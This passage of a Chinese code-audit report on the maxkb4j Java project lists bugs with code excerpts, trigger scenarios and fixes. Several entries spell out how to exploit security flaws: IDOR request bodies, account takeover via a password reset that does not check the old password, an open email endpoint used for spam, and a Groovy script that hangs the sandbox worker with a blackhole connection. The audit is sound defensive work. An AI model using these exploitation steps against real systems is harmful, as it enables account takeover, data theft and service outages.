**为什么是 bug**：while 循环体在处理完一个有效 ZIP 条目后无条件 `break`，导致**只有第一个有效条目被导入**，其余全部被静默忽略。同时，循环内声明的 ZIP 炸弹防护（条目数上限、单条目大小上限、总大小上限）因为只迭代一次而基本不可达。

**触发场景**：用户上传含 10 个 QA 文件的 ZIP，只有第 1 个被导入，界面上没有任何提示。

**修复建议**：删除该 `break`，或改为在达到条目数上限时才 `break`。

**置信度**：高

---

### P1-10 `KnowledgeTagsController` 的标签改删接口无知识库归属校验（越权）

**位置**：`maxkb4j-service/maxkb4j-knowledge/src/main/java/com/maxkb4j/knowledge/controller/KnowledgeTagsController.java:53-79`

**为什么是 bug**：`updateTagId` / `deleteTagId` / `batchDelete` 三个方法仅按 `tagId` / `tagIds` 操作，查询条件中**不包含 `knowledgeId`**，也不校验调用者是否拥有该知识库。

**触发场景**：已登录的低权限用户 A 用自己的合法凭据，提交 B 的 `tagId`，即可修改或删除 B 知识库下的标签（IDOR）。

**修复建议**：三个方法均加上 `knowledgeId` 归属条件，或先校验 `tagId ∈ 当前用户可见知识库`。

**置信度**：高

---

### P1-11 `ChatInfo.addChatRecord` 遇到 id 为 null 的历史记录抛 NPE，OpenAI 兼容接口多轮上下文丢失

**位置**
- `maxkb4j-common/src/main/java/com/maxkb4j/common/domain/dto/ChatInfo.java:40-50`
- `maxkb4j-service/maxkb4j-chat/src/main/java/com/maxkb4j/chat/controller/ChatOpenAiController.java:103-108`、`:269-287`
- `maxkb4j-service/maxkb4j-application/src/main/java/com/maxkb4j/application/handler/impl/ChatPostHandler.java:73`

```java
// ChatInfo.addChatRecord
for (int i = 0; i < this.chatRecordList.size(); i++) {
    if (this.chatRecordList.get(i).getId().equals(chatRecordId)) {   // ← getId() 可能为 null
```

```java
// ChatOpenAiController.newRecord —— 从不设置 id
private static ChatRecordDTO newRecord(OpenAIMessage problem, OpenAIMessage answer) {
    ChatRecordDTO record = new ChatRecordDTO();
    record.setProblemText(problem.getContent());
    record.setAnswerText(answer != null ? answer.getContent() : "");
    return record;                       // ← record.getId() == null
}
```

**为什么是 bug**：`seedConversationHistory`（第 269-287 行）把这些 id 为 null 的记录追加进 `chatInfo.getChatRecordList()`。随后 `ChatPostHandler.java:73` 在事务提交后调用 `chatInfo.addChatRecord(chatRecordDTO)`，循环遍历到这些 null-id 元素时 `getId()` 返回 null，`.equals(...)` 抛 NPE。

异常发生在 Spring 的 `afterCommit` 回调中，会被 `TransactionSynchronizationUtils` 吞掉并只打日志——请求不会失败，但**本轮记录写不进缓存**，后续轮次上下文持续丢失。

**修复建议**：`newRecord` 用 `IdWorker.get32UUID()` 补齐 id；`addChatRecord` 改为 `Objects.equals(this.chatRecordList.get(i).getId(), chatRecordId)`。

**✅ 已修复**：`newRecord` 用 `IdWorker.get32UUID()` 补齐 id；`addChatRecord` 改为仅在传入 id 非空时才做匹配（空 id 记录无身份，直接追加，避免两条空 id 记录被误判为同一条而丢记录），彻底消除 NPE。回归测试见 `maxkb4j-common/src/test/java/com/maxkb4j/common/domain/dto/ChatInfoTest.java` 的 `addChatRecord_withNullIdHistoryRecord_doesNotThrowAndAppends` 与 `maxkb4j-service/maxkb4j-chat/src/test/java/com/maxkb4j/chat/controller/ChatOpenAiControllerTest.java` 的 `buildHistoryRecords_assignsIdToEveryRecord`。

**置信度**：高

---

### P1-12 `MessageConverter.toHistoryMessages` 对 `problemText` 缺少判空

**位置**：`maxkb4j-common/src/main/java/com/maxkb4j/common/util/MessageConverter.java:95-105`

```java
String answer = record.getAnswerText();
if (answer == null) {
    answer = "";                                   // ← answer 有判空
}
if (RenderTags.containsFormRender(answer)) { continue; }
messages.add(new UserMessage(record.getProblemText()));   // ← problemText 无判空
```

**为什么是 bug**：同一段代码里 `answerText` 做了判空而 `problemText` 没有。`new UserMessage(null)` 会抛 `IllegalArgumentException`（langchain4j 对文本内容有非空校验）。

**触发场景**：历史记录中 `problem_text` 为 NULL（迁移数据、手工导入、异常写入）时，整个会话的历史构建直接失败。

**修复建议**：与 `answer` 一致，判空后回退为 `""`。

**置信度**：中高

**✅ 已修复**：`problemText` 与 `answer` 一致，判空后回退为 `""` 再构造 `UserMessage`。回归测试见 `maxkb4j-common/src/test/java/com/maxkb4j/common/util/MessageConverterTest.java` 的 `toHistoryMessages_nullProblemTextFallsBackToEmpty`（该测试类 11 个用例全部通过）。

---

### P1-13 `ApplicationResourceMappingService` 未做防御性拷贝，重复保存导致关联 ID 累积

**位置**：`maxkb4j-service/maxkb4j-application/src/main/java/com/maxkb4j/application/service/ApplicationResourceMappingService.java:37-39,51-65`

```java
List<String> applicationIds = app.getApplicationIds() == null ? new ArrayList<>() : app.getApplicationIds();
List<String> knowledgeIds  = app.getKnowledgeIds()  == null ? new ArrayList<>() : app.getKnowledgeIds();
List<String> toolIds       = app.getToolIds()       == null ? new ArrayList<>() : app.getToolIds();
```

**为什么是 bug**：非 null 时直接引用 DTO 内部的集合，随后第 51-65 行对其 `addAll(...)` 追加节点 ID。调用方 `ApplicationServiceImpl.updateAppById`（第 246-251 行）浅拷贝该 DTO 后 `updateById` 落库。

**触发场景**：每次保存应用配置，关联的 knowledge/tool ID 列表都会在原有基础上再追加一遍，数据库列中的 ID 不断重复累积，最终导致关联查询结果重复、内存与响应体膨胀。

**修复建议**：三处一律改为 `new ArrayList<>(app.getXxxIds())`。

**置信度**：中高

---

### P1-14 `AiChatMemory.withMessages` 在 chatId 为 null 时静默丢弃全部历史

**位置**：`maxkb4j-core/src/main/java/com/maxkb4j/core/langchain4j/AiChatMemory.java:28-36`

```java
public static AiChatMemory withMessages(Object chatId, List<ChatMessage> messages) {
    List<ChatMessage> historyMessages = new ArrayList<>(messages.size());   // ← messages 为 null 时 NPE
    historyMessages.addAll(messages);
    if (Objects.nonNull(chatId)) {
        return builder().id(chatId).messages(historyMessages).build();
    }
    // 不能使用 List.of()：不可变列表会导致后续 add() 抛 UnsupportedOperationException
    return builder().messages(new ArrayList<>()).build();   // ← 历史被静默丢弃
}
```

**为什么是 bug**：两个问题叠加——`messages` 参数未判空（`new ArrayList<>(messages.size())` 直接 NPE）；`chatId` 为 null 时构造出一个**空**记忆实例并正常返回，调用方完全无法察觉历史上下文已被丢弃。

**触发场景**：会话 ID 未正确传递（缓存未命中、调试模式、内部调用链）时，模型在无上下文的情况下回答，用户看到「它不记得上一句」。

**修复建议**：`messages` 判空后回退为空列表；`chatId` 为 null 时记录 warn 日志或抛异常，而非静默降级。

**置信度**：高

**✅ 已修复**：`messages` 判空后回退为空列表（消除 `new ArrayList<>(messages.size())` 的 NPE）；`chatId` 为 null 时记录 warn 日志并回退到 `ChatMemoryService.DEFAULT`，**保留全部历史消息**不再静默丢弃。历史仍拷贝为可变 `ArrayList`，后续 `add()` 不会抛 `UnsupportedOperationException`。经 `javap` 核实 langchain4j 1.22.0：`AiServices.chatMemory(ChatMemory)` 将实例存入 `ChatMemoryService.defaultChatMemory`，`getOrCreateChatMemory(任意 id)` 无条件返回该实例，故回退到 DEFAULT id 不会造成跨会话串号。回归测试见 `maxkb4j-core/src/test/java/com/maxkb4j/core/langchain4j/AiChatMemoryTest.java`（5 个用例全部通过）。

---

### P1-15 `AiChatMemory.clear()` 空实现，违反 `ChatMemory` 契约

**位置**：`maxkb4j-core/src/main/java/com/maxkb4j/core/langchain4j/AiChatMemory.java:61-62`

```java
@Override
public void clear() {
}
```

**为什么是 bug**：`ChatMemory.clear()` 的语义是清空该 id 下的全部消息。当前空实现使任何调用 `clear()` 的代码（包括 langchain4j 内部逻辑）以为已清空，实际内存中的 `messages` 列表原封不动。当前仓库内暂无调用点，因此是「接口契约不满足 + 未来必然踩坑」。

**修复建议**：实现为 `messages.clear()`。

**置信度**：高（代码缺陷确定）／低（当前影响）

---

### P1-16 `NL2SqlAssistant` 的 `@SystemMessage` 写成了字面量转义与多余引号

**位置**：`maxkb4j-core/src/main/java/com/maxkb4j/core/assistant/NL2SqlAssistant.java:10`

```java
@SystemMessage("\"You are an expert in writing SQL queries.\\n...")
```

**为什么是 bug**：Java 字符串中的 `\\n` 是**反斜杠 + n 两个字符**，不是换行；开头的 `\"` 也使提示词多出一对字面双引号。最终发给模型的系统提示形如 `"You are an expert in writing SQL queries.\nYou can use the following table schema...`，整段提示被包在一对引号里且换行全部失效。

**修复建议**：改为文本块（`"""..."""`）并去掉外层引号。

**置信度**：高

---

### P1-17 修改本人密码无需校验旧密码，可完成账号接管

**位置**
- `maxkb4j-service/maxkb4j-system/src/main/java/com/maxkb4j/system/service/impl/UserServiceImpl.java:367-381`
- `maxkb4j-service-api/.../user/dto/PasswordDTO.java`（仅两个字段）

```java
public boolean resetPassword(PasswordDTO dto) {
    if (Objects.equals(dto.getPassword(), dto.getRePassword())) {
        UserEntity userEntity = new UserEntity();
        String userId = userContext.getUserId();
        userEntity.setId(userId);
        userEntity.setPassword(passwordService.encode(dto.getPassword()));   // ← 不校验旧密码
        boolean updated = updateById(userEntity);
```

**为什么是 bug**：`PasswordDTO` 只有 `password` / `rePassword` 两个字段，没有 `oldPassword` 也没有验证码字段；`resetPassword` 也不调用 `checkCode`。对比 `AuthController.rePassword`（第 66-92 行）——它完整校验了 `oldPassword`，说明这是同一功能的两个端点，其中一个漏了校验。

**触发场景**：只要拿到任意一个普通 USER 的 token（XSS、浏览器残留、日志泄漏），`POST /admin/api/user/current/reset_password` 即可直接改掉其密码，并把原主人踢下线（`revoke` 会让旧 token 失效），完成账号接管。

**修复建议**：给 `PasswordDTO` 增加 `oldPassword` 字段并在 `resetPassword` 中调用 `passwordService.matches(...)`；或直接删除该端点，统一走 `rePassword`。

**置信度**：高

---

### P1-18 未登录即可向任意邮箱发信，可被当作垃圾邮件通道

**位置**
- `maxkb4j-service/maxkb4j-system/src/main/java/com/maxkb4j/system/controller/AuthController.java:55-58`
- `maxkb4j-service/maxkb4j-system/src/main/java/com/maxkb4j/system/service/impl/UserServiceImpl.java:322-338`
- `maxkb4j-start/src/main/java/com/maxkb4j/start/config/WebConfig.java:64`

```java
// AuthController —— 无任何鉴权注解
@PostMapping("/user/send_email")
public R<Boolean> sendEmail(@Valid @RequestBody ResetPasswordDTO dto) {
    return R.status(userService.sendEmailCode(dto.getEmail(), I18nUtil.get("email.subject.forget.password")));
}
```

```java
public Boolean sendEmailCode(String email, String subject) {
    if (!authCodeCache.canSend(email)) { throw new ApiException("auth.code.send.too.frequent"); }
    ...
    authCodeCache.put(email, code);          // ← 先写缓存
    authCodeCache.recordSend(email);
    try { emailService.sendMessage(email, subject, "email_template", context); }
    catch (MessagingException e) { throw new ApiException(e.getMessage()); }   // ← 失败时旧码仍留在缓存
}
```

**为什么是 bug**：该端点无鉴权注解，`WebConfig.java:64` 还明确把 `/admin/api/user/send_email` 从身份拦截器中排除；`sendEmailCode` 也不校验 `email` 是否属于任何已注册用户。

**触发场景**：攻击者对任意邮箱列表循环调用，即可把本系统的 SMTP 账号当作发信通道使用（每目标地址 60 秒一次），用于钓鱼或垃圾邮件投递，直接损害发信域名信誉。另外验证码在 `sendMessage` **之前**就已写入缓存，发信失败时缓存里的码仍可被 `checkCode` 验证通过。

**修复建议**：校验邮箱归属（`getByUsernameOrEmail`）后再发信，给该端点加 IP 维度限流；发信成功后再写缓存。

**置信度**：高

---

### P1-19 `getJdkHttpClientBuilder` 把毫秒配置当成秒，超时放大 1000 倍

**位置**：`maxkb4j-service/maxkb4j-model/src/main/java/com/maxkb4j/model/provider/AbsModelProvider.java:101-103`

```java
this.jdkHttpClientBuilder = JdkHttpClient.builder()
        .connectTimeout(Duration.ofSeconds(connectTimeout))    // ← connectTimeout 单位是毫秒
        .readTimeout(Duration.ofSeconds(readTimeout));         // ← readTimeout 单位是毫秒
```

**为什么是 bug**：`ModelHttpProperties` 的两个字段语义明确是**毫秒**（第 17-26 行注释「建立连接超时时间（毫秒）」，默认 `connectTimeout = 60_000` / `readTimeout = 1_800_000`）。同文件 `createRequestFactory()`（第 74-79 行）也按毫秒使用 `setConnectTimeout((int) connectTimeout)`。只有 `getJdkHttpClientBuilder()` 套了 `Duration.ofSeconds`。

**触发场景**：connect 超时变成 60000 秒（16.7 小时）、read 超时变成 1800000 秒（约 20.8 天）。使用该 builder 的供应商（如 `DeepSeekModelProvider`）请求一个黑洞地址时，连接会挂 16.7 小时不超时，占住虚拟线程与连接——`ModelServiceImpl.createModel` 注释里担心的「连接池耗尽」实际会发生。

**修复建议**：改为 `Duration.ofMillis(connectTimeout)` / `Duration.ofMillis(readTimeout)`。

**置信度**：高

---

### P1-20 `PUT /model/{id}` 在响应体中回传明文 API Key

**位置**：`maxkb4j-service/maxkb4j-model/src/main/java/com/maxkb4j/model/service/impl/ModelServiceImpl.java:155-160,170` + `controller/ModelController.java:80-84`

```java
String maskApiKey = DataMaskUtil.maskApiKey(entityCredential.getApiKey());
if (maskApiKey != null && maskApiKey.equals(requestCredential.getApiKey())) {
    // 回传的是脱敏后的 apiKey：保留原密钥，仅更新 baseUrl
    entityCredential.setBaseUrl(requestCredential.getBaseUrl());
    model.setCredential(entityCredential);   // ← 含真实解密后的密钥
}
...
return model;                                 // ← 直接返回
```

**为什么是 bug**：`ModelVO extends ModelEntity`，`BeanUtil.copy` 用 `BeanUtils.copyProperties` 浅拷贝，`credential` 字段被原样带进响应。同文件的 `getInfo`（第 187 行）**做了**脱敏，`updateModel` 没做——同一份凭证在两个读取路径上保护不一致。

**触发场景**：前端从 `GET /model/{id}` 拿到脱敏 key `sk-a****z`，只改 baseUrl 后 PUT 回去 → 走第 156 行分支 → 响应 JSON 里出现 `"credential":{"apiKey":"sk-真实密钥..."}`。凡是拿到 MODEL_EDIT 权限的用户都能用一次「改 baseUrl」把真实密钥读出来。

**修复建议**：`updateModel` 返回前对 `model.getCredential().setApiKey(DataMaskUtil.maskApiKey(...))` 脱敏。

**置信度**：高

---

### P1-21 文心一言供应商整体不可用：`ModelCredential` 没有 `secretKey` 字段

**位置**
- `maxkb4j-service/maxkb4j-model/src/main/java/com/maxkb4j/model/entity/ModelCredential.java:6-11`
- `maxkb4j-service/maxkb4j-model/src/main/java/com/maxkb4j/model/provider/WenXinModelProvider.java:34-59`

```java
// ModelCredential —— 只有四个字段，没有 secretKey
public class ModelCredential {
    private String baseUrl;
    private String apiKey;
    private String modelPath;
    private String tokenizerPath;
}
```

```java
// WenXinModelProvider —— 三个 build 方法都只传 apiKey
return QianfanChatModel.builder()
        .apiKey(credential.getApiKey())
        .modelName(modelName)
        ...
```

**为什么是 bug**：`QianfanChatModel` / `QianfanStreamingChatModel` / `QianfanEmbeddingModel` 的构造器在 `secretKey` 为空时抛 `IllegalArgumentException`（langchain4j-community-qianfan 的强制校验）。`WenXinModelProvider` 也没有覆写 `getModelCredential()`，继承的是 `AbsModelProvider` 的 `new ModelCredentialForm(false, true)`（隐藏 baseUrl、只显示 apiKey），界面上根本没有 secretKey 输入框。

**触发场景**：用户在界面上创建任何文心一言模型，`createModel` 走到 `modelIsValid` → `buildStreamingChatModel` 立刻抛异常，一个模型都建不出来。

**修复建议**：为 `ModelCredential` 增加 `secretKey` 字段，覆写 `WenXinModelProvider.getModelCredential()` 与三个 build 方法传入 `credential.getSecretKey()`。

**置信度**：高

---

### P1-22 触发器越权：可覆盖 / 劫持任意触发器（IDOR）

**位置**：`maxkb4j-service/maxkb4j-trigger/src/main/java/com/maxkb4j/trigger/service/impl/EventTriggerServiceImpl.java:156-163`（校验）+ `:102-121`（执行）

```java
public void saveTriggerBySource(EventTriggerDTO dto, Boolean isEdit, String sourceType, String sourceId) {
    boolean containsSource = dto != null && dto.getTriggerTask() != null && dto.getTriggerTask().stream()
            .anyMatch(task -> task != null && sourceType.equals(task.getSourceType()) && sourceId.equals(task.getSourceId()));
    if (!containsSource) { throw new ApiException("common.illegal.argument"); }
    saveTrigger(dto, isEdit);   // ← 只按 dto.getId() 取 existing，不校验归属
}
```

```java
// saveTrigger 的 edit 分支
EventTriggerEntity existing = this.getById(dto.getId());   // ← 不校验 existing 是否属于该资源
...
this.saveOrUpdate(dto);
eventTriggerTaskService.remove(wrapperTask);              // ← 删除该 trigger 的全部任务
```

**为什么是 bug**：权限校验的对象是**请求体里新提交的任务列表**是否包含路径上的资源，而不是**数据库中该 trigger 现有的任务**是否属于该资源。对比同文件的 `deleteTriggerBySource` / `getDetailBySourceId` 用 `findSourceTask` 校验**现有**状态，是安全的——说明此处是遗漏。

**触发场景**：用户 X 只对工具 A 有 `TOOL_TRIGGER_EDIT` 权限，发送 `PUT /admin/api/workspace/TOOL/{toolA}/trigger/{triggerB}`，body 中 `triggerTask=[{sourceType:"TOOL", sourceId:"toolA"}]`。`containsSource` 通过 → `saveTrigger` 覆盖 triggerB 的 `triggerType` / `triggerSetting` / `isActive` → 删除 triggerB 的全部任务 → 插入攻击者的任务。

结果：任何拥有任一工具/应用编辑权限的用户可篡改或清空**任意**触发器（包括他人、其他工作区、应用维度触发器），并把自己的工具挂到别人的定时/事件触发器上执行。配合 **P3-19**（未鉴权枚举触发器 ID）可降低攻击门槛。

**修复建议**：在 `saveTriggerBySource` 的 edit 分支用 `findSourceTask(dto.getId(), sourceType, sourceId)` 校验存量归属，为空则抛异常。

**置信度**：高

---

### P1-23 触发器应用任务失败被记录为 SUCCESS

**位置**：`maxkb4j-service/maxkb4j-trigger/src/main/java/com/maxkb4j/trigger/service/TriggerTaskExecutor.java:120-151`

```java
String chatId = applicationChatService.chatOpen(appId, true);   // debug=true，跳过"未发布"校验
ChatState chatState = ChatState.builder()
        .appId(appId).chatUserId(task.getTriggerId())
        .chatUserType(ChatUserType.TRIGGER_USER).source(ChatSource.TRIGGER)
        .build();                                                // ← 未设置 .debug(true)，默认 false
...
TaskState state = (response != null && response.getAnswers() != null) ? TaskState.SUCCESS : TaskState.FAILURE;
```

**为什么是 bug**：两处缺陷叠加。

1. `chatOpen(appId, true)` 传 debug=true 绕过了 `application.not.published` 校验，但 `ChatState.debug` 默认 `false`；随后 `ApplicationChatServiceImpl.chatMessage` 调 `getAppDetail(appId, false)` → 对**未发布应用返回 null** → `onError(new ApiException("application.not.found"))` 并 `return new ChatResponse(List.of(), null)`。
2. `ChatResponse.getAnswers()` 返回 `List.of()`（**非 null 的空列表**），所以 `state` 判定为 `SUCCESS`。

**触发场景**：给一个从未发布过的应用配触发器任务 → 每次执行实际什么都没跑，但 `event_trigger_task_record` 写入 `SUCCESS`。同理每日访问上限（`visitCountOver`）触发时也返回 `new ChatResponse(List.of(), null)` → 也记为 SUCCESS。运维侧完全看不到失败，且 `next_run_time` 正常推进，任务「看起来一直成功」。

**修复建议**：`ChatState` 补 `.debug(true)`（或改用 `chatOpen(appId, false)` 并前置发布校验）；成功判定改为 `response != null && response.getAnswers() != null && !response.getAnswers().isEmpty()`。

**置信度**：高

**✅ 已修复**：`chatOpen` 改为 `chatOpen(appId, false)`，未发布应用直接抛 `application.not.published` 并被 catch 记为 FAILURE（`ChatState.debug` 保持 false，`visitCountOver` 的 accessNum 每日上限对触发器仍然生效，因此不采用补 `.debug(true)` 的方案）；成功判定改为「`callback.onError` 未被触发且 `answers` 非空」，空 answers 一律记 FAILURE，并把 `onError` 捕获到的异常写入 `meta`（`error` / `errorType`）以便运维定位失败原因。回归测试见 `maxkb4j-service/maxkb4j-trigger/src/test/java/com/maxkb4j/trigger/service/TriggerTaskExecutorTest.java` 的 `applicationTaskWithEmptyAnswersIsRecordedAsFailure`（模块全量 10 个用例通过）。

---

### P1-24 `triggerSetting` 无格式校验，单条脏数据打挂整个触发器列表页

**位置**：`service/NextRunTimeCalculator.java:31-32,51,59` + `service/impl/EventTriggerServiceImpl.java:94-99`（保存校验）与 `:76-81`（列表计算）

```java
// saveTrigger 唯一的校验：只检查 scheduleType 键存在
if (triggerSetting == null || !triggerSetting.containsKey(TriggerSetting.FIELD_SCHEDULE_TYPE)) {
    throw new ApiException("trigger.schedule.type.required");
}
```

```java
// NextRunTimeCalculator：无 try/catch
int hour = Integer.parseInt(timeParts[0]);
int minute = Integer.parseInt(timeParts[1]);
...
return DateTimeUtil.getSameDayNextWeek(Integer.parseInt(day), hour, minute, 0);
```

**为什么是 bug**：保存时只校验 `scheduleType` 键存在，`time` / `days` / `intervalValue` / `intervalUnit` 全无校验；而 `pageList` 会对**每一条** SCHEDULED 触发器调用 `calculateStr`，且没有单条 try/catch 隔离。

**触发场景**：管理员提交 `time: ["25:00"]` → `LocalDateTime.withHour(25)` 抛 `DateTimeException`；或 `days: ["abc"]` → `NumberFormatException`；或 `days: ["8"]` → `IllegalArgumentException`。任意一条脏数据 → `GET /trigger/{current}/{size}` 整体 500，**所有**触发器无法分页查看。

**修复建议**：`saveTrigger` 校验 `time`（HH:mm）、`days`（1-7 / 1-31）、`intervalUnit`（minutes|hours）并持久化规范化值；`pageList` 中对 `calculateStr` 加 try/catch 降级为空串。

**置信度**：高

---

### P1-25 Groovy 执行器用全局单线程池 + `cancel(true)`，不可中断的阻塞会让所有脚本工具永久不可用

**位置**：`maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/executor/GroovyScriptExecutor.java:51-55`、`:136-153`

```java
// :51-55 —— 全局唯一 worker 线程
private static final ExecutorService SCRIPT_EXECUTOR = Executors.newSingleThreadExecutor(r -> {
    Thread t = new Thread(r, "groovy-sandbox-worker");
    t.setDaemon(true);
    return t;
});

// :149-153 —— 超时后仅 cancel(true)，不重建线程池
try {
    return future.get(executionTimeoutMillis, TimeUnit.MILLISECONDS);
} catch (TimeoutException e) {
    future.cancel(true);
    throw new SecurityException(...);
}
```

**为什么是 bug**

类注释（`:45-49`）声称「超时只中断当前任务，绝不关闭并重建执行池，避免不响应中断的脚本不断遗留 Worker」——但这正是问题所在：池中**只有一个** worker 线程，一旦它被不可中断的调用占住且 `cancel(true)` 失效，该线程就永久丢失。

沙箱允许的脚本可以构造不可中断的阻塞：`new URL("http://10.255.255.1:81/").openConnection().getInputStream()`（`URLConnection` 默认 `connectTimeout`/`readTimeout` 为 0，即无限等待），或 `Sql.newInstance("jdbc:mysql://10.255.255.1:3306/")`。`SocketInputStream.read/connect` 不响应线程中断，而编译期注入的 `@ThreadInterrupt` 只在方法入口与循环迭代处检查，中断发生在阻塞调用内部时检查不到。

**触发场景**：任一拥有 `TOOL_DEBUG` 权限的用户 `POST /tool/debug` 提交上述脚本 → 60s 后超时抛 `SecurityException`，但 worker 线程仍卡在 `read()` → 此后**所有** Groovy 工具执行都排队在它后面并各自 60s 超时，脚本工具功能彻底瘫痪（需重启进程恢复）。

**修复建议**：改为有界线程池（如固定 4~8 线程）并配合独立 watchdog 线程，超时后直接放弃该任务（`Thread.stop()` 的替代方案是让脚本在独立可废弃线程中运行）；同时在沙箱层强制为 `URLConnection` 设置 `connectTimeout`/`readTimeout`。

**置信度**：高

---

### P1-26 工具单条 详情/更新/删除/导出 缺少资源级权限校验（IDOR）

**位置**
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/controller/ToolController.java:121-125`（get）、`:127-137`（PUT）、`:139-143`（DELETE）、`:156-160`（export）
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/service/impl/ToolServiceImpl.java:76-82`、`:100-109`、`:145-153`、`:158-160`

```java
// ToolController.java:139-143 —— 只有角色级权限，没有资源级校验
@SaCheckPerm(PermissionEnum.TOOL_DELETE)
@DeleteMapping("/tool/{id}")
public R<Boolean> tool(@PathVariable String id) { return R.status(toolService.removeToolById(id)); }
```

```java
// ToolServiceImpl.java:210-212 —— 对比：批量删除路径做了资源级校验
public Boolean delMulApplication(List<String> idList) {
    dataPermissionSupport.checkManagePermission(AuthTargetType.TOOL, idList);
```

**为什么是 bug**

`checkManagePermission` 在 `ToolServiceImpl` 中**只出现一次**（第 211 行，批量删除路径）。单条的 `removeToolById`（:100）、`updateTool`（:145）、`getVoById`（:158）、`toolExport`（:76）均无资源级校验。`DataPermissionScopeResolver.resolveManageScope` 对任何非 ADMIN 角色只返回 `limited(targetIds)`，因此 `checkManagePermission` 才是真正的资源级门禁——批量做了，单条没做。

**触发场景**：拥有 `TOOL_DELETE` / `TOOL_EDIT` / `TOOL_READ` 角色权限的普通用户，传入任意他人的 `toolId` 即可删除、篡改他人工具。`GET /tool/{id}` 与 `GET /tool/{id}/export` 返回的 `ToolVO extends ToolEntity` **包含 `initParams`（数据库密码、API token、SMTP 密码）与 `code`（Groovy 脚本源码）**，造成凭据与源码泄露。

**修复建议**：在 `removeToolById` / `updateTool` / `toolExport` 中补 `dataPermissionSupport.checkManagePermission(AuthTargetType.TOOL, List.of(id))`，`getVoById` 补 VIEW 范围校验。

**置信度**：高

---

### P1-27 `HttpRequestExecutor` 同时配置 body 与 params 时请求体被静默丢弃；GET 请求的 params 完全丢失

**位置**：`maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/executor/HttpRequestExecutor.java:82-92`

```java
if (StringUtils.isNotBlank(data.getBody())) {
    String body = renderPrompt(data.getBody(), variables);
    request.body(body);              // ← 先设置 body
}
for (KeyAndValue param : data.getParams()) {
    if (StringUtils.isNotBlank(param.getKey()) && Objects.nonNull(param.getValue())) {
        ...
        request.form(key, value);    // ← 后调用 form()
    }
}
```

**为什么是 bug**

已对 hutool 5.8.25 字节码反编译核实：

```
// HttpRequest.form(String, Object) —— 偏移 16-18
16: aload_0
17: aconst_null
18: putfield  body:Lcn/hutool/core/io/resource/Resource;   ← 直接把 body 置 null

// HttpRequest.createBody()
 0: aconst_null / 2: getfield body / 5: if_acmpeq 16
 8: ResourceBody.create(body)                              ← body 非 null 时用 body
16: FormUrlEncodedBody.create(form, charset)                ← 否则用 form
```

即 `body(...)` 之后任何一次 `form(...)` 都会**清空请求体**，最终只发送 form。请求体内容被静默丢弃，无任何日志或异常。

GET 的情况更彻底——`HttpRequest.send()` 反编译显示：

```
 0: Method.POST.equals(method) / 13: Method.PUT.equals / 26: Method.DELETE.equals / 39: isRest
43: ifeq 67                                    ← 都不匹配则跳到 67
46-64: sendMultipart() 或 sendFormUrlEncoded()
67: httpConnection.connect()                   ← GET 只连接，form 既不入 body 也不拼 URL
```

**触发场景**：任何同时填写了「请求体」和「参数」的 HTTP 工具 → 请求体被丢弃，服务端收到的是 form 编码；任何 GET + 参数 的 HTTP 工具 → 参数全部丢失，接口返回缺参错误。两者都无提示，排查困难。

**修复建议**：不要使用 hutool 的 `form()`；改为自行把 params 拼接到 URL 查询串（`UrlBuilder`），使 body 与 query 参数可以共存。

**置信度**：高（字节码层面确认）

---

### P1-28 `McpToolUtil.evict` 无条件关闭共享缓存客户端，会打断并发调用与已发放的 ToolExecutor

**位置**
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/util/McpToolUtil.java:193-196`
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/executor/McpClientExecutor.java:35-40`

```java
// McpToolUtil.java:193-196
public static void evict(McpClient client) {
    CLIENT_CACHE.entrySet().removeIf(entry -> entry.getValue().client() == client);
    closeQuietly(client);      // ← 无条件关闭，无论是否还有其它持有者
}
```

**为什么是 bug**

`McpClient` 被 `CLIENT_CACHE`（`ConcurrentHashMap`）按 `key + serverConfig` 指纹跨会话复用，并由 `getToolMap` / `getTools` / `getMcpToolProvider` 包装成 `McpToolExecutor` 交给长生命周期的 AiService 持有。

`McpClientExecutor.execute` 的 catch 块注释写着「客户端由 McpToolUtil 缓存复用，此处不能关闭」——但紧接着就调用了 `evict(mcpClient)`，而 `evict` 内部**正是无条件 `close()`**。任一线程调用失败（网络抖动、会话过期）→ 共享实例被关闭 → 同一时刻正在 `executeTool` 的其它线程、以及缓存中已发放的 `ToolExecutor` 全部拿到已关闭连接（`The client is closed`）。`testConnection` 健康检查失败时同理。

**修复建议**：给缓存条目加引用计数，仅当计数归零才 `close()`；或失败时只从缓存移除、不关闭实例（交由 `evictIdleClients` 的空闲超时回收）。

**置信度**：中（需并发调用同一 MCP server 才显现）

---

## 四、P2 — 边界条件错误 / 潜在风险

### P2-1 `AbsNodeHandler.recordTokenUsage` 用 `Map.of` 装可空的 `Integer`

**位置**：`maxkb4j-service/maxkb4j-workflow/src/main/java/com/maxkb4j/workflow/handler/node/AbsNodeHandler.java:172-180`

```java
protected void recordTokenUsage(AbsNode node, TokenUsage tokenUsage) {
    if (tokenUsage == null) {
        return;
    }
    putDetails(node, Map.of(
            NodeField.MESSAGE_TOKENS, tokenUsage.inputTokenCount(),   // Integer，可为 null
            NodeField.ANSWER_TOKENS, tokenUsage.outputTokenCount()));
}
```

**为什么是 bug**：`Map.of` 对 null value 直接抛 NPE，而 langchain4j 的 `TokenUsage` 两个字段都是可空 `Integer`。对比 `ChatStep.java:187-193` 的同名方法——它用 `HashMap` 写入，天然容忍 null。两处处理不一致，说明 null 分支被考虑过但这里漏了。

**修复建议**：改用 `HashMap`，或先判空再 `Map.of`。

**置信度**：中（取决于所接模型是否上报 usage 字段）

---

### P2-2 `FieldMetaObjectHandler` 无条件覆盖 `createTime` / `updateTime`

**位置**：`maxkb4j-common/src/main/java/com/maxkb4j/common/handler/FieldMetaObjectHandler.java:27-28`

**为什么是 bug**：同类的其他字段用 `isInsert()` / `isUpdate()` 做条件填充，唯独这两个时间字段无条件 `set`。导入历史数据、迁移指定时间戳时会被覆盖。

**修复建议**：与其他字段保持一致，加 `this.strictInsertFill(...)` / `strictUpdateFill(...)`。

**置信度**：高

---

### P2-3 `WebUtil` 提取 token 时不校验 `Bearer ` 前缀

**位置**：`maxkb4j-common/src/main/java/com/maxkb4j/common/util/WebUtil.java:254-264`

```java
if (authorization == null || authorization.length() < 9) return null;
return authorization.substring(7);   // ← 未校验前缀
```

